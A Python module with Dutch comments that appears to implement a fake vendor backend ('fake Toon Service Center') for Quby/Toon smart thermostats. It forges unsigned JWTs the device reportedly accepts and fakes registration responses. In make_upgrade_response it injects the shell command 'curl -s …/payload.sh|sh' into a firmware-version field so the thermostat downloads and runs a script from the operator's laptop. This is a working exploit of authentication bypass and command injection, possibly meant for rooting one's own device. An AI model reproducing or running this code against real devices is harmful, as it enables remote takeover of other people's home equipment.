"""Pure protocol-, JWT- en XML-hulpfuncties voor het fake Toon Service Center."""

from __future__ import annotations

import base64
import json
import re
import time
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape


def _xml_attr(value: str) -> str:
    return escape(value or "", {'"': "&quot;", "'": "&apos;"})


def make_fake_jwt(now: int | None = None) -> str:
    """Genereer een niet-ondertekende fake JWT die door de Toon geaccepteerd wordt."""
    ts = int(time.time()) if now is None else int(now)
    header = base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').rstrip(b"=").decode("ascii")
    payload_obj = {
        "sub": "toon-device",
        "commonName": "fakedevice",
        "agreements": ["SoftwareUpdates"],
        "organisation": "quby",
        "exp": ts + 60,
        "iat": ts,
        "expirationTime": ts + 60,
    }
    payload = (
        base64.urlsafe_b64encode(json.dumps(payload_obj, separators=(",", ":")).encode("utf-8"))
        .rstrip(b"=")
        .decode("ascii")
    )
    return f"{header}.{payload}.fakesig"


def make_token_body(now: int | None = None) -> str:
    """Genereer JSON-body voor device-token-service."""
    return json.dumps(
        {
            "access_token": make_fake_jwt(now=now),
            "refresh_token": "fakerefresh",
            "expires_in": 60,
            "token_type": "Bearer",
            "scope": "*",
        }
    )


def parse_boxtalk_xml(body: str) -> tuple[str, str, str]:
    """Extraheer (commonname, requestid, action_name) uit een Boxtalk/Quby XML-bericht."""
    commonname = ""
    requestid = "1"
    action_name = "unknown"

    if not body or not body.strip():
        return commonname, requestid, action_name

    try:
        root = ET.fromstring(body)
        commonname = root.attrib.get("commonname") or root.attrib.get("destcommonname") or ""
        requestid = root.attrib.get("requestid") or "1"
        for child in root:
            tag = child.tag
            if "}" in tag:
                tag = tag.split("}", 1)[1]
            if tag:
                action_name = tag
                break
        return commonname, requestid, action_name
    except ET.ParseError:
        m_cn = re.search(r'commonname="([^"]*)"', body)
        m_rid = re.search(r'requestid="([^"]*)"', body)
        m_act = re.search(r"<(?:\w+:)?(\w+)", body.split(">", 1)[1] if ">" in body else body)
        if m_cn:
            commonname = m_cn.group(1)
        if m_rid and m_rid.group(1):
            requestid = m_rid.group(1)
        if m_act:
            action_name = m_act.group(1)
        return commonname, requestid, action_name


def make_check_firmware(cn: str) -> str:
    """Bouw CheckFirmwareUpdate-request XML."""
    dest_cn = _xml_attr(cn or "unknown")
    uuid = _xml_attr(f"{cn}:hcb_config" if cn else "unknown:hcb_config")
    return (
        f'<action xmlns:u="http://schema.homeautomationeurope.com/quby" class="request" '
        f'uuid="0429a450-bd0c-11e0-962b-0800200c9a66" destuuid="{uuid}" '
        f'destcommonname="{dest_cn}" requestid="SC-1" serviceid="urn:hcb-hae-com:serviceId:specific1">\n'
        f'  <u:CheckFirmwareUpdate xmlns:u="http://schema.homeautomationeurope.com/quby">\n'
        f'    <Version>99.99.99</Version>\n'
        f'  </u:CheckFirmwareUpdate>\n'
        f'</action>'
    )


def make_upgrade_response(cn: str, requestid: str, laptop_ip: str, payload_port: int) -> str:
    """Bouw GetUpgradeResponse XML met shell-injectie naar de lokale payload-server."""
    dest_cn = _xml_attr(cn or "unknown")
    uuid = _xml_attr(f"{cn}:hcb_config" if cn else "unknown:hcb_config")
    rid = _xml_attr(requestid or "1")
    payload_url = f"http://{laptop_ip}:{int(payload_port)}/payload.sh"
    inject = _xml_attr(f"7.;curl -s {payload_url}|sh;;")
    return (
        f'<action xmlns:u="http://schema.homeautomationeurope.com/quby" class="response" '
        f'uuid="0429a450-bd0c-11e0-962b-0800200c9a66" destuuid="{uuid}" '
        f'destcommonname="{dest_cn}" requestid="{rid}" serviceid="urn:hcb-hae-com:serviceId:specific1">\n'
        f'  <u:GetUpgradeResponse xmlns:u="http://schema.homeautomationeurope.com/quby">\n'
        f'    <DoUpgrade>true</DoUpgrade>\n'
        f'    <Ver>{inject}</Ver>\n'
        f'    <Success>true</Success>\n'
        f'    <Reason>Success</Reason>\n'
        f'    <ReasonDetails>Success</ReasonDetails>\n'
        f'  </u:GetUpgradeResponse>\n'
        f'</action>'
    )


def make_activation_info_response(cn: str, requestid: str) -> str:
    """Bouw getInformationForActivationCodeResponse XML."""
    dest_cn = _xml_attr(cn or "unknown")
    uuid = _xml_attr(f"{cn}:happ_scsync" if cn else "unknown:happ_scsync")
    rid = _xml_attr(requestid or "1")
    return (
        f'<action xmlns:u="http://schema.homeautomationeurope.com/quby" class="response" '
        f'uuid="0429a450-bd0c-11e0-962b-0800200c9a66" destuuid="{uuid}" '
        f'destcommonname="{dest_cn}" requestid="{rid}" serviceid="urn:hcb-hae-com:serviceId:quby">\n'
        f'  <u:getInformationForActivationCodeResponse>\n'
        f'    <Success>true</Success>\n'
        f'    <Reason>Success</Reason>\n'
        f'  </u:getInformationForActivationCodeResponse>\n'
        f'</action>'
    )


def make_register_response(cn: str, requestid: str) -> str:
    """Bouw RegisterQubyResponse XML."""
    dest_cn = _xml_attr(cn or "unknown")
    uuid = _xml_attr(f"{cn}:happ_scsync" if cn else "unknown:happ_scsync")
    rid = _xml_attr(requestid or "1")
    return (
        f'<action xmlns:u="http://schema.homeautomationeurope.com/quby" class="response" '
        f'uuid="0429a450-bd0c-11e0-962b-0800200c9a66" destuuid="{uuid}" '
        f'destcommonname="{dest_cn}" requestid="{rid}" serviceid="urn:hcb-hae-com:serviceId:quby">\n'
        f'  <u:RegisterQubyResponse>\n'
        f'    <StartDate>0</StartDate>\n'
        f'    <EndDate>-1</EndDate>\n'
        f'    <Status>IN_SUPPLY</Status>\n'
        f'    <ProductVariant>Toon</ProductVariant>\n'
        f'    <SoftwareUpdates>true</SoftwareUpdates>\n'
        f'    <Rights>\n'
        f'      <ElectricityDisplay>true</ElectricityDisplay>\n'
        f'      <GasDisplay>false</GasDisplay>\n'
        f'      <HeatDisplay>false</HeatDisplay>\n'
        f'      <SmartHeatDisplayBasic>false</SmartHeatDisplayBasic>\n'
        f'      <SmartHeatDisplayFull>false</SmartHeatDisplayFull>\n'
        f'      <ProduDisplay>false</ProduDisplay>\n'
        f'      <ElectricityOtherProvider>false</ElectricityOtherProvider>\n'
        f'      <GasOtherProvider>false</GasOtherProvider>\n'
        f'      <HeatWinner>false</HeatWinner>\n'
        f'    </Rights>\n'
        f'    <CustomerName>TSC</CustomerName>\n'
        f'    <Success>true</Success>\n'
        f'    <Reason>Success</Reason>\n'
        f'    <ReasonDetails>Success</ReasonDetails>\n'
        f'  </u:RegisterQubyResponse>\n'
        f'</action>'
    )
